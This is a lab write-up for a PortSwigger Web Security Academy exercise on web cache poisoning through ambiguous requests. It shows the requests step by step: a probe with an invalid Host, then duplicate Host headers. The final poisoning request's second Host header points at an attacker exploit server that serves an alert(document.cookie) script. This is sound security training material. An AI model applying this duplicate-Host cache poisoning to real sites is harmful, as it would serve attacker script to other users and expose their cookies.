---
title: "Web Cache Poisoning via Ambiguous Requests | PortSwigger"
description: >-
  Web Cache Poisoning via Ambiguous Requests notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Web Cache Poisoning via Ambiguous Requests

### Web Cache Poisoning via Ambiguous Requests

{% embed URL="https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests" %}

**Description of lab**

This lab is vulnerable to a **web cache poisoning** due to differences in how the **Cache System** and **Backend Server** interpret ambiguous requests. /
A legitimate user regularly visits the home page of the site.

** Target:**/
Poison the cache so that the home page runs `alert(document.cookie)` in the victim's browser.

**Observation initiale**

* HTTP responses contain a header indicating a 30 seconds** cache age (`Age: 30`), confirming the use of a cache mechanism.
* The behavior of the server varies according to the structure of the query, especially at the `Host` header.

<figure><img src="../../.gitbook/assets/{5232B863-E49B-4E10-8B83-FBFB200598F6}.png" alt=""><figcaption></figcaption></figure>

**Test with invalid Host**

Changing the `Host` header with a non-existent value:

```http
Host: wfwfkowf.com
```

The returned answer is a  Gateway Timeout  error, indicating that the server is trying to resolve this value:

{% code overflow="wrap" %}
```html
<html>
    <head>
        <title>
            Server Error: Gateway Timeout
        </title>
    </head>
    <body>
        <h1>
            Server Error: Gateway Timeout (1) connecting to wfwfkowf.com
        </h1>
    </body>
</html>
```
{% endcode %}

This approach is blocked and therefore cannot be exploited directly

<figure><img src="../../.gitbook/assets/{105A788A-5ED4-4E9B-BC06-EB543BBC96B7}.png" alt=""><figcaption></figcaption></figure>

**Use of two Host headers**

Sending **two `Host` headers in the same query**:

```http
Host: 0a7600890341e19d80ad0d880001003c.h1-web-security-academy.net
Host: test.com
```

* The application normally responds.
* The value of the **second Host** is reflected in the client-side loaded resource (e.g. in a `src` attribute).

<figure><img src="../../.gitbook/assets/{BF64614C-FCEF-4BAA-A329-083C1193419E}.png" alt=""><figcaption></figcaption></figure>

This reveals an inconsistent ** interpretation** between the cache and the back-end

**Payload preparation**

On the operating server, a JavaScript file is created:

/resources/js/tracking.js

Contenu :

```javascript
alert(document.cookie);
```

<figure><img src="../../.gitbook/assets/{2DC4AD49-6C97-43E6-A6F7-608EA00968E0}.png" alt=""><figcaption></figcaption></figure>

**Cache Poisoning**

A new query is sent with two `Host` headers, the second pointing to the operating server:

```http
Host: 0a7600890341e19d80ad0d880001003c.h1-web-security-academy.net
Host: exploit-0a78008803c6e19880480c08010e0021.exploit-server.net
```

* The back-end accepts the request.
* The cache records the poison response.

<figure><img src="../../.gitbook/assets/{50E2AB8C-BBDF-4DFB-B1B7-295DDAD37EB9}.png" alt=""><figcaption></figcaption></figure>

The home page now refers to the JavaScript script hosted on the attacker's server.

<figure><img src="../../.gitbook/assets/{95B67D8D-6F06-4037-BBF6-CF03A3C05949}.png" alt="" width="545"><figcaption></figcaption></figure>
